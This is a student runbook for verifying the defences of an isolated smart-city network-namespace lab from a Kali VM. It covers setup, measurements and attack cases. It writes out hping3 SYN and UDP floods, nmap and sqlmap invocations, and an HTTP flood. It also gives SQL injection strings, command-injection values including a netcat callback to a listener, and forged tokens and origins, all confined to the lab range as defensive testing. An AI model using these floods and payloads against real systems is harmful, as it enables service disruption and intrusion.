# Kali Runbook: Adversarial Verification of the netns Profile

Plan Task 6.2, brief Tasks 1.B, 1.C and the "Adversarial Verification" items of Task 2.
The student runs this; every step gives the command, the expected observation, what to save and
the screenshot to take. Nothing here has been run as root by the author: sections 0.3 and 9 say
what was and was not checked.

> **SAFETY BOX. Read before every session.**
>
> 1. Attack **only addresses inside `10.50.0.0/16`**, and only through the Kali NIC that is
>    attached to the bridge `sc-wan`. Never point `hping3`, `nmap`, `sqlmap`, Locust or Burp at a
>    public address, a cloud address, the university network, the home router or the host's other
>    addresses. Flooding a machine you do not own is a criminal offence and gets a cloud account
>    closed.
> 2. Before any flood: in Kali, **take the other NIC down** (`sudo ip link set eth0 down`), so
>    that a mistyped address has no route out. Check with `ip route`: the only routes left must be
>    `10.50.0.0/24 dev eth1` and `10.50.0.0/16 via 10.50.0.1`.
> 3. The host guard table (`sudo nft list table inet sc_wan_guard`) must be loaded: it stops the
>    VM from reaching host services and from being routed anywhere by the host. `netns-up.sh`
>    loads it unless `--no-host-guard` was given. Do not give that option on the local lab.
> 4. The cloud VM of section 8 is **never flooded** and never scanned from anywhere but your own
>    machine against your own VM.
> 5. Every flood command below is wrapped in `timeout 120`. Do not remove it.

Addresses used throughout:

| What | Address |
|---|---|
| Router, WAN side | 10.50.0.1 |
| Kali VM (`eth1`) | 10.50.0.50 |
| Host on the WAN bridge (legitimate clients) | 10.50.0.254, residents 10.50.0.101 to .150 |
| banking (public API) | 10.50.10.2:8443 |
| emergency / officer and probe station | 10.50.20.2:9543 / 10.50.20.9 |
| crypto | 10.50.30.2:9100 |
| city | 10.50.40.2:9443 (normal), :9444 (priority) |
| monitor | 10.50.50.2:9700/udp, :9701 |

Run names: `<scenario>-<profile>-<n>`, for example `synflood-hardened-2`. Raw files go to
`evidence/phase6/raw/` (git-ignored); tables, screenshots and summaries to `evidence/phase6/`.

---

## 0. First run, in order (copy and paste)

Each `sudo` step says what it changes on the host and how to undo it. Nothing here survives a
reboot except the six `sc-*` users, file ownership under `run/` and the append-only flag, which
`sandbox-run.sh cleanup` undoes. Steps 1 to 3 need no root.

**Step 1. Packages** (once). Changes: installs packages. Undo: `pacman -Rs` the same names.

```
sudo pacman -S --needed nftables iproute2 tcpdump wireshark-cli conntrack-tools e2fsprogs jq curl
python3 -m venv ~/locust-venv && ~/locust-venv/bin/pip install locust
```

**Step 2. Build, test, keys** (your own user).

```
./build.sh && ./test.sh
./run.sh provision
scripts/check-config-keys.sh
```

Expected: `Build OK`, all tests PASS, `Provisioned .../run`, five `ok` lines.

**Step 3. Rehearsal without root** (optional, about 4 minutes; changes nothing outside a private
namespace, except that `e2e` adds a few payments to `run/`).

```
network/rehearse-rootless.sh          # scripts, both rule sets, fail-closed behaviour, teardown
network/rehearse-rootless.sh e2e      # the five real services, login, payment, probe, LoadClient, 19 attack cases
```

Expected: two `SUMMARY: 39 passed, 0 failed, 1 skipped`, only `[PASS]` lines, `nothing left
behind`; for `e2e` also `SUMMARY: 19 of 19 blocked`. It proves the scripts, the rules and the
services' addressing. It proves nothing about systemd sandboxing, OS users, performance or the VM.

**Step 4. Lab up.**

```
sudo network/netns-up.sh --profile hardened
```

Changes on the host: network namespaces `sc-router`, `sc-dmz`, `sc-safety`, `sc-sandbox`,
`sc-ot`, `sc-mgmt`, `sc-res`; bridge `sc-wan` with 10.50.0.254 and 10.50.0.101 to .150; route
10.50.0.0/16 via 10.50.0.1; nftables table `inet sc_wan_guard`; `net.netfilter.nf_log_all_netns=1`
(old value saved); markers in `/run/sc-netns`. No file outside `/run` is written. Undo:
`sudo network/netns-down.sh`. If the script fails half-way it stops forwarding and sets the
bridge down by itself.

**Step 5. Service users and file ownership.**

```
sudo network/sandbox-run.sh prepare
```

Changes: creates system users `sc-monitor`, `sc-city`, `sc-crypto`, `sc-emergency`, `sc-banking`,
`sc-probe` (no login shell, no home); `run/<service>` becomes owned by its user with mode 0700,
`run/officer` by `sc-probe`, `run/pub` and `run/ca` by root. From now on `./run.sh` (dev
profile) and `rehearse-rootless.sh e2e` cannot read `run/` until the undo. Undo:
`sudo network/sandbox-run.sh cleanup` (add `--remove-users` to delete the users).

**Step 6. Start the services.**

```
sudo network/sandbox-run.sh all hardened
sudo network/sandbox-run.sh status
sudo network/sandbox-run.sh seal-audit
sudo network/wan-client.sh setup hardened
```

Changes: five transient systemd units `sc-monitor`, `sc-city`, `sc-crypto`, `sc-emergency`,
`sc-banking` (same classes and arguments as `./run.sh all`, the monitor with `--headless`, plus
the JVM options of `network/lib.sh`); `chattr +a` on `run/city/audit.log`; a client directory
`evidence/phase6/raw/wan-client/` owned by you (CA certificate, a trust store, a copy of the demo
users' passwords, two client profile files). The users file is written by the banking service,
so `wan-client.sh` treats it as untrusted: it refuses a symbolic link, reads the file with
`sc-banking`'s identity, copies it only if every line is `name password`, and never passes it
through a shell. Undo: `sudo network/sandbox-run.sh stop all`,
`sudo network/sandbox-run.sh unseal-audit`, `rm -r evidence/phase6/raw/wan-client`.

Expected from `status`: five lines `active`, each with its own user, its namespace,
`CapEff: 0000000000000000`, `NoNewPrivs: 1`, `Seccomp: 2`. Screenshot **S-01**.
If a unit does not stay up: `sudo network/sandbox-run.sh logs <service> -n 50`. A JVM that dies
at start with `Operation not permitted` is hitting the system call filter: start again with
`sudo SC_SECCOMP=0 network/sandbox-run.sh ...` and note it in the report.

**Step 7. One request by hand** (your own user; proves the path WAN, router, banking, city).

```
B=https://10.50.10.2:8443; CA="--cacert evidence/phase6/raw/wan-client/ca.pem"; J='Content-Type: application/json'
TOKEN=$(network/wan-client.sh login)     # first demo user; "login res007" for another
curl -s $CA -X POST $B/api/pay -H "$J" -H "Authorization: Bearer $TOKEN" \
     -d '{"service":"EV_CHARGE","target":"charger-07","amount":100,"method":"FIAT"}' | jq .
```

Expected: `{"paymentId":..., "state":"COMMITTED", "receipt":{... "status":"EXECUTED" ...},
"refund":null}`. Screenshot **S-05**.

**Step 8. Isolation check.**

```
sudo network/verify-isolation.sh | tee evidence/phase6/verify-isolation-hardened.txt
```

Changes: none that persist (it opens and drops test connections, and runs two short-lived
units in the crypto sandbox). Expected: `SUMMARY: N passed, 0 failed`. Screenshots **S-03**
(parts A to C), **S-04** (parts D to F with the counter table). Evidence for criterion 8.

**Step 9. Kali VM** (section 0.1 below), then **one measurement run** (section 1: capture, probe,
load, attack, collect), then the scenarios of section 2 and the cases of section 3.

**Step 10. Tear-down** (section 6).

```
sudo network/sandbox-run.sh cleanup
sudo network/netns-down.sh
```

### 0.1 Kali VM on the WAN bridge, pinned to CPUs 10-11

The bridge `sc-wan` must exist before the VM starts (step 4). Changes on the host: one more port
on `sc-wan` (the VM's NIC), CPU affinity of the VM's threads. Undo: shut the VM down or detach
the NIC (`virsh detach-interface kali bridge --config`). While the NIC is attached,
`netns-down.sh` keeps the bridge (down, without host address) and the guard table.

libvirt / virt-manager:

```
virsh attach-interface --domain kali --type bridge --source sc-wan --model virtio --config
virsh start kali
virsh vcpupin kali 0 10 && virsh vcpupin kali 1 11      # VM with 2 vCPUs
virsh emulatorpin kali 10-11                            # I/O and vhost threads too
virsh vcpupin kali; virsh emulatorpin kali              # screenshot S-02
```

VirtualBox: Settings, Network, Adapter 2, "Bridged Adapter", Name `sc-wan`, Promiscuous Mode
"Deny". After the VM has started:

```
taskset -a -cp 10,11 "$(pgrep -f 'VirtualBoxVM.*--startvm' | head -n 1)"
```

Inside Kali (`eth1` is the bridged NIC; check with `ip -br link`):

```
sudo ip addr add 10.50.0.50/24 dev eth1 && sudo ip link set eth1 up
sudo ip route add 10.50.0.0/16 via 10.50.0.1
sudo apt install -y nmap hping3 sqlmap tcpreplay jq pipx && pipx install locust   # while eth0 is still up
sudo ip link set eth0 down                                                          # safety box, item 2
ping -c 3 10.50.0.1
curl -sk -o /dev/null -w '%{http_code}\n' https://10.50.10.2:8443/api/balance       # expected 401
```

Copy the Locust file, the CA certificate and one demo account to Kali from the host (the host
may open connections into the lab; the reverse is blocked by the guard):

```
W=evidence/phase6/raw/wan-client
head -n 1 $W/banking/seed-users.txt > /tmp/kali-user.txt
scp network/locustfile.py $W/ca.pem /tmp/kali-user.txt kali@10.50.0.50:
```

CPU layout, part of the method (spec 8.1) and to be stated in the report: city, emergency and
the probe on CPUs 0-3, banking 4-7, crypto 8, monitor 9, the legitimate load generator 8-9
(`wan-client.sh load`), Kali 10-11. No load or flood generator shares a core with city,
emergency or the probe.

### 0.2 Who runs where

| Tool | Runs | Identity and files | Source address seen by the router |
|---|---|---|---|
| The five services | `sandbox-run.sh all`, one unit each | `sc-<service>`, `run/<service>` | 10.50.<zone>.2 |
| `AvailabilityProbe` (Emergency Override) | `sandbox-run.sh probe`, namespace `sc-safety` | `sc-probe`, `run/officer` (certificate `officer-01`), officer login from `run/emergency/seed-officers.txt` (read by root, passed in the environment) | 10.50.20.9 (never crosses the router; metric datagrams to the monitor do) |
| Telemetry probe | inside the monitor (10 Hz, 120 s window) | `sc-monitor`, monitor identity | 10.50.50.2 |
| `LoadClient` | `wan-client.sh load`, namespace `sc-res`, as you | client directory | 10.50.0.151 to .200, one per resident (flood option: .201 to .250) |
| Locust `LegitResident` | host, as you | client directory | 10.50.0.101 to .150 (`SC_SOURCES`) |
| `AttackClient` | `attack-run.sh`, each case from its position | see `attack-run.sh list` | 10.50.0.254, 10.50.10.2 or 10.50.30.2 |
| curl, Burp, Nmap, hping3, sqlmap, Locust `FloodUser` | Kali VM | one demo account | 10.50.0.50 |

`AttackClient all` and `RunExperiment` are dev-profile tools: the first plays every attacker
position from one process, the second starts its own services on loopback addresses. In the
netns profile they are replaced by `attack-run.sh` and by the procedure of section 1.

---

## 1. One measurement run (the procedure every scenario of section 2 uses)

Timeline: capture starts at T-5 s, probe and legitimate load at T0, attack at T0+20 s for 120 s,
everything stops at T0+150 s. The first 20 s are warm-up and are discarded (spec 8.1).

1. **Profile and clean state** (terminal 1, host):
   ```
   P=hardened; RUN=synflood-$P-1
   sudo network/sandbox-run.sh stop all
   sudo network/netns-up.sh --profile $P
   sudo ip netns exec sc-router conntrack -F
   sudo network/sandbox-run.sh all $P
   sudo network/wan-client.sh setup $P
   ```
   `netns-up.sh` reloads the rule set (counters and meters start at 0) and the tc configuration.
   Flushing conntrack removes half-open entries of the previous run (in baseline they live 120 s).
   Before the first run of each scenario also give the residents fresh accounts (a 120 s run
   spends about 15 % of a resident's balance): `sudo network/sandbox-run.sh reset-bank $P`.
2. **Capture** (terminal 2, host):
   ```
   sudo network/capture.sh $RUN 160
   ```
3. **Availability probe** (terminal 3, host): Emergency Override from the officer station at
   10 Hz with a 250 ms deadline, per-probe rows to `run/officer/$RUN/emergency.csv`:
   ```
   sudo network/sandbox-run.sh probe $P -- --seconds 150 --csv run/officer/$RUN
   ```
   It prints one line per second and ends with
   `SUMMARY emergency attempts=... ok=... late=... failed=... availability=...%`.
   The officer's login is taken from `run/emergency/seed-officers.txt` in the same careful way
   and handed to the unit as a systemd credential, not in the environment or on a command line.
   A probe counts as failed if it is late (over 250 ms from its scheduled time), unanswered,
   answered with an error or with a receipt that is not a fresh `EXECUTED` receipt for the
   command that was sent, or could not be sent.
   Telemetry is probed by the monitor itself (Mgmt zone, monitor identity, same rate and
   deadline): column `telemetry_avail_pct` of `run/monitor/metrics.csv`, a sliding 120 s window.
   The value to report is the row whose `ts_ms` is the end of the attack window (T0+140 s).
   `--telemetry` of the probe is a dev-profile option: one process cannot be in two zones.
4. **Legitimate load** (terminal 4, host): 50 residents, 200 requests/s offered, one source
   address per resident. Primary tool `LoadClient` (open loop, verifies every receipt):
   ```
   sudo network/wan-client.sh load --rate 200 --users 50 --seconds 120 --warmup 20 \
        --mix ev=70,transit=15,utility=10,crypto=5 --seed 1 \
        --out evidence/phase6/raw/$RUN-load.csv --summary evidence/phase6/raw/$RUN-load.txt
   ```
   The profiles limit crypto-funded actuations to 5 per user and hour
   (`banking.crypto.maxPerHour`); this load sends about 28 per user, and the bank answers the
   ones over the limit with 429, which LoadClient would count as rate-limit refusals. For a
   measurement run set `banking.crypto.maxPerHour=0` in `config/netns.properties` and
   `config/netns-baseline.properties` before `sandbox-run.sh start` (the bank prints a warning
   at start), note it with the run, and restore the files afterwards (`git checkout config/`).
   It logs the 50 residents in first (password hashing is slow by design), prints `MEASURE_START <epoch ms>` when the
   warm-up ends (start the attack then), and at the end the table per flow (sent, ok, p50, p95,
   p99) and the line `offered ... successful ... errors ... legitimate requests refused ...
   (429: ..., 503: ...), pending ...`. Second, independent tool (closed loop), for one run per
   condition:
   ```
   W=evidence/phase6/raw/wan-client
   SC_USERS=$W/banking/seed-users.txt SC_CA=$W/ca.pem SC_SOURCES=101-150 \
   ~/locust-venv/bin/locust -f network/locustfile.py LegitResident --headless -u 50 -r 50 \
        -H https://10.50.10.2:8443 -t 140s --csv evidence/phase6/raw/$RUN-legit --csv-full-history --only-summary
   ```
5. **Attack** (Kali), started when `MEASURE_START` appears, exactly as given in section 2.
6. **Stop and collect** (host), after the capture has ended:
   ```
   sudo network/tc-qos.sh show > evidence/phase6/raw/$RUN-tc.txt
   sudo ip netns exec sc-router nft list counters table inet sc_filter > evidence/phase6/raw/$RUN-counters.txt
   sudo journalctl -k --since -4min -g 'sc-drop' --no-pager > evidence/phase6/raw/$RUN-kernel.txt
   sudo cp run/officer/$RUN/emergency.csv evidence/phase6/raw/$RUN-emergency.csv
   sudo cp run/monitor/metrics.csv evidence/phase6/raw/$RUN-metrics.csv
   for s in banking city emergency monitor; do sudo network/sandbox-run.sh logs $s --since -4min > evidence/phase6/raw/$RUN-$s.log; done
   sudo chown -R "$USER" evidence/phase6
   ```
   `metrics.csv` has one row per second with the columns `ts_ms, pay_p50_ms, pay_p95_ms,
   pay_p99_ms, offered_rps, ok_rps, err_pct, legit_rejected_pct, cmd_p95_ms,
   emergency_avail_pct, telemetry_avail_pct, alerts, rejected_datagrams` (empty where there is no
   value). It is the monitor's view; the report's latency and rejection figures come from the
   load tool, the availability figures from the probe summary and from `telemetry_avail_pct`.
7. **SYN rates from the capture** (fills the two SYN columns of the table):
   ```
   tshark -r evidence/phase6/raw/$RUN-wan.pcap -q -z 'io,stat,1,tcp.flags.syn==1 && tcp.flags.ack==0 && tcp.dstport==8443'
   tshark -r evidence/phase6/raw/$RUN-dmz.pcap -q -z 'io,stat,1,tcp.flags.syn==1 && tcp.flags.ack==0 && tcp.dstport==8443'
   ```
   Report the mean of the rows inside the 120 s attack window.
8. **Fill one row** of the results table (section 7) and wait 30 s before the next run.

Dashboard: for one run per scenario and profile, start the monitor with `--gui` (header of
`sandbox-run.sh`) and take the screenshot at about T0+80 s. Otherwise the monitor runs headless
and `metrics.csv` holds the same figures per second. If the audit panel shows MISMATCH after an
experiment in which the witness refused a checkpoint, investigate, then acknowledge with
`sudo network/sandbox-run.sh stop monitor; sudo network/sandbox-run.sh exec monitor --
/usr/bin/java -cp out/main:lib/h2-2.3.232.jar tr.smartcity.monitoring.MonitorMain
config/netns.properties --ack-conflicts`, and start the monitor again.

---

## 2. Scenarios (each: baseline 3 runs, hardened 3 runs)

Order: all baseline runs first, then all hardened runs, so the profile is switched once.

### 2.0 `normal`: no attack

Steps 1 to 4 and 6 to 8 of section 1, no step 5. This is the reference for criterion 1 (p95 of
fiat EV charging at most 250 ms) and for the legitimate-rejection rate without an attacker.

### 2.1 Reconnaissance (once per profile, not under load)

```
sudo nmap -sS -sV -p- -T4 --max-retries 1 --min-rate 1000 --reason -oA nmap-banking-$P 10.50.10.2
sudo nmap -sS -Pn -p 22,80,443,8443,9100,9443,9444,9543,9701 --reason -oA nmap-zones-$P \
     10.50.10.2 10.50.20.2 10.50.30.2 10.50.40.2 10.50.50.2 10.50.0.1
sudo nmap -sU -Pn -p 9700 --reason 10.50.50.2
nmap --script ssl-enum-ciphers -p 8443 10.50.10.2
```

| | Expected observation |
|---|---|
| Both profiles | `8443/tcp open` on 10.50.10.2 and nothing else: every other port and every other zone address is `filtered` (`no-response`). The zone policy is the same in both profiles. UDP 9700 `open\|filtered` (no reply either way; the router's `cnt_drop_wan` counter shows the drop). TLS: TLSv1.3 only. |
| Difference | Hardened only: the SYN scan of 8443 itself is rate limited, `cnt_drop_syn_source` rises. |

Artefacts: `nmap-*.nmap`, capture `recon-$P-wan.pcap` (`sudo network/capture.sh recon-$P 200`
before the scan), `nft list counters`. Screenshots **S-10** nmap output, **S-11** Wireshark on
the WAN capture with filter `tcp.flags.syn == 1 && tcp.flags.ack == 0` next to the DMZ capture
(only port 8443 appears there).

### 2.2 `synflood`: TCP SYN flood on the public port

```
sudo timeout 120 hping3 -S --flood -p 8443 10.50.10.2
```

Variant with forged sources, one extra run per profile (`synflood-spoof-$P-1`):

```
sudo timeout 120 hping3 -S --flood --rand-source -p 8443 10.50.10.2
```

| | Expected observation (to be confirmed by the measurements) |
|---|---|
| Baseline | Every SYN is forwarded: SYN rate at DMZ about equal to SYN rate at WAN. banking's SYN queue fills (SYN cookies are off in baseline), new legitimate connections stall or fail; established kept-alive connections continue. The router's connection table grows (`conntrack entries` line in the counters snapshot). Forged sources: SYN-ACKs go to the router and die there (no route), visible on `rt-dmz` only. |
| Hardened | SYN rate at DMZ is capped near the per-source limit (10/s, burst 20) while the WAN side shows the full flood. `cnt_drop_syn_source` and `cnt_drop_conn_limit` rise by about the number of flood packets. Forged sources: dropped before conntrack, `cnt_drop_spoof` rises, nothing reaches the DMZ. Probes and legitimate load are unaffected within the noise of the `normal` runs. |

Screenshots **S-20** Wireshark I/O graph of `$RUN-wan.pcap` and `$RUN-dmz.pcap` with the SYN
filter, **S-21** `nft list counters` after the run, **S-22** dashboard during the flood.

### 2.3 `udpflood`: UDP flood

```
sudo timeout 120 hping3 --udp --flood -p 8443 10.50.10.2
sudo timeout 120 hping3 --udp --flood -p 9700 10.50.50.2      # second half of the scenario: the metrics port
```

Expected, both profiles: no UDP flow from the WAN is in the flow table, so the router drops all
of it (`cnt_drop_wan`); nothing appears on `rt-dmz` or `rt-mgmt`. The cost is the router's CPU
time on the Kali cores. The difference between profiles should be small; if the probes suffer in
baseline, the cause is CPU sharing, not forwarding, and the report must say so.

### 2.4 `httpflood`: application-layer flood with Locust

```
locust -f locustfile.py FloodUser --headless -u 400 -r 200 -H https://10.50.10.2:8443 \
       -t 120s --csv httpflood-$P-$N --only-summary
```

| | Expected observation |
|---|---|
| Baseline | 400 TLS connections are accepted; every `/api/login` costs one PBKDF2 computation, banking's workers and queue saturate, legitimate requests queue behind the flood: p95 rises and requests fail with `503` or time out. With `defence.prioritySplit=false` the load that banking passes on shares the city's resources with the priority path; the probes show whether Emergency Override and telemetry stay above 99.5 %. |
| Hardened | The router admits at most 20 tracked connections from 10.50.0.50; the token bucket answers the rest with `429` (20 requests/s per source, burst 40). Legitimate residents, each on its own address, stay inside their buckets. Flood status table: mostly `429` and `no response`. |

Record the flood's offered rate (`Requests/s`, Aggregated row of `httpflood-*_stats.csv`) and
its status table. Cross-check without Kali (same position on the WAN, addresses 10.50.0.201..):
add `--flood 256 --flood-sources 1` to the `wan-client.sh load` line; LoadClient then prints the
share of flood requests that got past 429/503. Screenshot **S-30** Locust summary on Kali, **S-31** dashboard.

One extra run, hardened only, `SC_FLOOD_USERNAMES=seeded`: shows the account lock-out being used
against residents who log in during the flood. Report it as a residual risk if residents are
locked out.

### 2.5 `combined`: SYN flood and HTTP flood together

Start both commands of 2.2 and 2.4 at T0+20 s in two Kali terminals. Expected: as the worse of
the two. This is the run the availability claim (criteria 2 and 3) is stated for.

---

## 3. Trust-boundary exploits from Kali

Run these against the **hardened** profile with the services up, no flood. Signature, RBAC and
SQL defences have no switch, so one run per case is enough; repeat the set once against baseline
to show the same result.

Because every link is TLS 1.3, a capture shows who talked to whom, how much, and how the
connection ended, not the payload. Each case is therefore proven by **three artefacts** that
carry the same timestamp:

1. **pcap**: `sudo network/capture.sh exploit-<case> 60` with `SC_SNAPLEN=0`, started before the
   attempt. Shows the connection from 10.50.0.50 and its end, or SYNs without any answer.
2. **server log line**: `sudo network/sandbox-run.sh logs banking --since -2min` (or `city`,
   `emergency`): the rejection with its reason.
3. **audit record or its proven absence**: for a command that reached the city, the `REJECTED`
   record in `run/city/audit.log` (`sudo grep -n '<reason or cmdId>' run/city/audit.log`). For a
   request stopped in banking or at the router, no command was issued: show the last audit index
   before and after (`sudo tail -n 1 run/city/audit.log | cut -d'|' -f1`) and the alert row in
   the dashboard or `metrics.csv`.

The scripted cases. `tools.AttackClient` has 19 cases; in the netns profile each runs from the
position its attacker holds (`sudo network/attack-run.sh list`). Run them all once per profile
with a capture, and keep the output:

```
sudo SC_SNAPLEN=0 network/capture.sh attack-$P 120 &
sudo network/attack-run.sh all $P | tee evidence/phase6/attack-$P.txt
```

Expected: 19 lines `BLOCKED`, each with the server's reply and, where the city audited the
rejection, `[audit #N]`; last line `SUMMARY: 19 of 19 blocked`. Screenshot **S-39**. The cases
E1 to E6 below repeat the important ones by hand from Kali, with Kali's own tools, which is what
the brief asks for; where a case needs a position inside a zone it names the `attack-run.sh`
case instead.

Session for the manual cases (Kali; `kali-user.txt` holds one line `user password`):

```
B=https://10.50.10.2:8443; CA="--cacert ca.pem"; J='Content-Type: application/json'
read -r U PW < kali-user.txt
TOKEN=$(curl -s $CA -X POST $B/api/login -H "$J" -d "{\"user\":\"$U\",\"password\":\"$PW\"}" | jq -r .token)
curl -s $CA -X POST $B/api/pay -H "$J" -H "Authorization: Bearer $TOKEN" \
     -d '{"service":"EV_CHARGE","target":"charger-07","amount":100,"method":"FIAT"}' | jq .
```

The API (`banking/ApiHandlers.java`): `POST /api/login {user, password}` answers
`{token, expiresInSec}`; `POST /api/pay {service, target, amount, method [, asset] [, txRef]}`
with the optional header `Idempotency-Key` answers `200 {paymentId, state, receipt, refund}`
when `COMMITTED`, `202` with the same shape while the outcome is pending, `409` with the same
shape plus `error` when `RELEASED`; `GET /api/balance`, `GET /api/history`,
`GET /api/payment?id=ID`, `POST /api/logout`. A `CRYPTO` payment must carry `txRef`. Errors are
`{"error":"code"}` with the codes `bad_json`, `bad_request`, `invalid_credentials`,
`unauthorized`, `forbidden_origin`, `not_found`, `method_not_allowed`, `body_too_large`,
`unsupported_media_type`. Expected for the legitimate request above: HTTP 200, `state`
`COMMITTED`, `receipt.status` `EXECUTED`.

Burp Suite alternative for E1 to E4: Proxy listener on 127.0.0.1:8080, `curl -x
http://127.0.0.1:8080 -k ...` once to get the request into HTTP history, "Send to Repeater",
then edit and resend. Screenshot the Repeater request and response panes.

### E1. Replay

| | |
|---|---|
| E1a command | Packet replay. Record your own valid payment: `sudo tcpdump -i eth1 -w legit.pcap host 10.50.10.2 and port 8443 &`, run the `curl ... /api/pay` above, stop tcpdump. Then `sudo tcpreplay -i eth1 legit.pcap`. |
| Expected | No second payment. The replayed SYN opens nothing usable: the replayed handshake and records belong to a finished TCP connection and to TLS keys the server no longer holds, so the server answers with RST or ignores the segments. `curl -s $CA $B/api/history -H "Authorization: Bearer $TOKEN"` lists the payment once; the audit log has one record for it. |
| E1b command | Replay at the HTTP layer. (1) Send the payment with `-H 'Idempotency-Key: demo-key-0001'` six times. (2) `curl -s $CA -X POST $B/api/logout -H "Authorization: Bearer $TOKEN"`, then resend the identical payment with the old token. (3) A `CRYPTO` payment with `"txRef":"KALIdemo0001"` twice. |
| Expected | (1) One payment: the same `paymentId` every time (200, or 202 while the first is still in flight), charged once (`/api/balance`). Scripted: `attack-run.sh double-spend-retry`. (2) `401 unauthorized`. (3) Second use `409 {"error":"tx_ref_reused"}`; scripted: `crypto-txref-reuse`. A request replayed inside the session without an idempotency key is a new payment by the same resident, by design: the anti-replay of constraint 4 protects the command channel banking to city, which Kali cannot reach (E5). |
| E1c command | Replay of a signed command envelope from inside the DMZ (the attacker who already owns the banking host), on the host: `sudo network/attack-run.sh replay`, then `stale-timestamp`, `future-timestamp`, `sequence-rewind`. |
| Expected | `BLOCKED      replay   first: EXECUTED; replayed: REJECTED/REPLAY_NONCE  [audit #N]`; the others `REJECTED/STALE_TIMESTAMP` and `REJECTED/REPLAY_SEQUENCE`. |
| Artefacts | pcap: WAN capture with `tcp.flags.reset == 1 \|\| tcp.analysis.retransmission`; OT capture for E1c (`tcp.port == 9443`). Log: banking for E1a/b, city for E1c. Audit: one `EXECUTED` record for E1a; the `REJECTED` record with its index for E1c. |
| Screenshot | **S-40** Wireshark with the replayed segments and the RSTs; **S-41** audit line of E1c. |

### E2. Forged or modified request and command

| | |
|---|---|
| E2a command | Modified body: resend the payment with `"target":"charger-99"` (unknown device), with `"amount":-5`, with `"service":"EMERGENCY_OVERRIDE","target":"corridor-a"`, and with an extra field `"issuer":"emergency"`. |
| Expected | `400 {"error":"bad_request"}` for the negative amount, the foreign service and the extra field; for the well-formed but unknown device either `400` or `409` with `state` `RELEASED` (the city refused it, nothing is charged). No stack trace or SQL text; balance unchanged. The resident API cannot name a command type: `service` is one of three values, unknown fields are refused, and banking chooses the command. |
| E2b command | Forged session token: `-H "Authorization: Bearer $(head -c 32 /dev/urandom \| base64)"`, and the real token with one character changed. |
| Expected | `401 {"error":"unauthorized"}`. |
| E2c command | Forged command to the city from outside: `openssl s_client -connect 10.50.40.2:9443 </dev/null` |
| Expected | Timeout: no route through the router (same as E5). |
| E2d command | Forged signature from inside the DMZ, on the host: `sudo network/attack-run.sh forged-signature` and `sudo network/attack-run.sh stolen-token-other-key`. |
| Expected | `BLOCKED`, `REJECTED/BAD_SIGNATURE` (altered target, and the attacker's own key) and `REJECTED/BAD_TOKEN`, each with its audit index. |
| Artefacts | pcap: short TLS exchange on 8443 ending in FIN (E2a, E2b); unanswered SYNs to 10.50.40.2 on the WAN capture and nothing on the OT capture (E2c); `tcp.port == 9443` on the OT capture (E2d). Log: banking `400`/`401` lines; city rejection line. Audit: index unchanged for E2a to E2c; `REJECTED` record for E2d. |
| Screenshot | **S-42** Repeater or terminal with the four `400` answers; **S-43** audit record `BAD_SIGNATURE`. |

### E3. Privilege escalation

| | |
|---|---|
| E3a command | Resident reads another resident. `/api/history` and `/api/balance` take no user parameter (the user is the session's), so the attempt is on the one endpoint that takes an identifier: `curl -s $CA "$B/api/payment?id=<paymentId of another resident>" -H "Authorization: Bearer $TOKEN"` (take the id from the host's step 7 payment), and `curl -s $CA "$B/api/history?user=res002" -H "Authorization: Bearer $TOKEN"`. |
| Expected | `404 {"error":"not_found"}`, the same answer as for an id that does not exist; the history call returns the caller's own payments only. Scripted: `attack-run.sh resident-reads-other`. |
| E3b command | Merchant outside its targets: log in as a merchant (`grep '^mer01 ' evidence/phase6/raw/wan-client/banking/seed-users.txt` on the host) and request `/api/payment?id=` of a payment on a target that is not assigned to it; `GET /api/history`. |
| Expected | `404 not_found`; the history lists payments on the merchant's own targets only. |
| E3c command | Resident acts as officer: `curl -m 5 -sk https://10.50.20.2:9543/` and `openssl s_client -connect 10.50.20.2:9543 </dev/null`. |
| Expected | Timeout: the emergency service is not reachable from the WAN at all (router), would require the client certificate `officer-01` (TLS) and an officer login (application). Three independent layers. |
| E3d command | Confused deputy through the bank, on the host: `sudo network/attack-run.sh out-of-scope` (the bank's payment key and token used for `EMERGENCY_OVERRIDE` and `THROTTLE_METER`, from inside the DMZ) and `sudo network/attack-run.sh resident-as-officer` (from the WAN). |
| Expected | `BLOCKED`, `REJECTED/OUT_OF_SCOPE` twice with an audit index; and `via the bank: HTTP 400 {"error":"bad_request"}; directly: connection refused ...`. |
| E3e command | Cross-site request: add `-H 'Origin: https://evil.example'` to the payment; send the token as a cookie instead of the header. |
| Expected | `403 {"error":"forbidden_origin"}`; `401 {"error":"unauthorized"}` for the cookie (tokens are accepted in `Authorization` only). Scripted: `attack-run.sh xsrf-origin`. |
| Artefacts | pcap: WAN capture, SYNs to 10.50.20.2:9543 with no answer; kernel log `sc-drop-wan: IN=rt-wan OUT=rt-safety SRC=10.50.0.50 DST=10.50.20.2 ... DPT=9543`. Log: banking `403` lines. Audit: `OUT_OF_SCOPE` record for E3d; unchanged index otherwise. |
| Screenshot | **S-44** the `403`/`401` answers; **S-45** kernel log line and `cnt_drop_wan`. |

### E4. SQL and command injection

| | |
|---|---|
| E4a command | `curl -s $CA -X POST $B/api/login -H "$J" -d "{\"user\":\"' OR '1'='1' --\",\"password\":\"' OR '1'='1\"}"` and `{"user":"res001'; DROP TABLE users;--","password":"x"}` |
| Expected | `401 {"error":"invalid_credentials"}`, the same body and similar timing as a wrong password; afterwards the legitimate login still works (table intact). Scripted: `attack-run.sh sqli-login`, `sqli-target`. |
| E4b command | `sqlmap -u "$B/api/login" --data '{"user":"a*","password":"b*"}' --headers "$J" --batch --level 2 --risk 1 --delay 0.3 --threads 1 --keep-alive --timeout 10 --flush-session --output-dir sqlmap-out` then the same against `/api/pay` with `--headers "$J\nAuthorization: Bearer $TOKEN"` and `--data '{"service":"EV_CHARGE","target":"charger-07*","amount":1,"method":"FIAT"}'`. |
| Why these options | `--risk 1` keeps to payloads that only read; no `--dump`, `--os-shell` or `--sql-shell`; one thread with a delay on a kept-alive connection stays under the token bucket and the router's connection limit, so the answer comes from the SQL layer and not from a limiter; `*` marks the JSON values as the injection points. |
| Expected | "all tested parameters do not appear to be injectable". The run takes minutes and produces `401`/`400` only. |
| E4c command | Command injection in an identifier: targets `charger-01; id`, `charger-01$(id)`, `` charger-01`id` ``, `charger-01 \| nc 10.50.0.50 4444`, with `nc -lvnp 4444` listening on Kali. |
| Expected | `400 {"error":"bad_request"}` (the target must match `[a-z0-9-]{1,40}`); nothing connects to the listener. No service ever starts a shell, and the DMZ may not open connections to the WAN in any case. `attack-run.sh command-injection-target` also sends the string in a correctly signed command straight to the city: `REJECTED/BAD_INPUT`, audited. |
